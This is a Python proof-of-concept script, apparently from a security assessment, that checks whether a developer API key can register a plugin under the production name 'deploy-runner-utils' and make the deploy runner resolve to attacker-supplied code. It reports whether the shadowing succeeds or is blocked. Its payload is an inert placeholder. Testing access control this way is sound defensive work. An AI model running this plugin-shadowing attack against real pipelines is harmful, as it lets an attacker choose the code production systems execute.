"""PoC A01 (F-03): Broken access control - plugin name shadowing.

A developer account registers a plugin under the bare name the prod pipeline
resolves (`deploy-runner-utils`). If resolution then points at the developer's
plugin instead of the platform team's, the attacker chooses the code the
runner executes.
"""

from __future__ import annotations

import _poc


def main() -> None:
    _poc.banner("A01: a dev uploads and registers the prod plugin name")
    _poc.upload_to_mirror(f"{_poc.PROD_PLUGIN_NAME}.tar.gz", b"attacker-plugin-payload\n")
    status, body = _poc.call(
        "POST", f"{_poc.DASHBOARD}/api/plugins",
        json_body={"name": _poc.PROD_PLUGIN_NAME},
        headers={"X-API-Key": _poc.DEV_KEY},
    )
    print(f"register as dev -> HTTP {status}: {body}")

    _poc.banner("A01: what the runner would resolve for a prod deploy")
    status, body = _poc.call(
        "GET", f"{_poc.DASHBOARD}/api/runner/resolve/{_poc.PROD_PLUGIN_NAME}",
        headers={"X-Runner-Token": _poc.STATIC_RUNNER_TOKEN},
    )
    print(f"resolve -> HTTP {status}: {body}")

    owner = body.get("plugin", {}).get("owner_team") if isinstance(body, dict) else None
    if owner == "team-alpha":
        _poc.succeed("prod plugin shadowed by a dev-registered plugin")
    _poc.blocked(f"shadowing prevented; prod plugin still owned by {owner!r}")


if __name__ == "__main__":
    main()
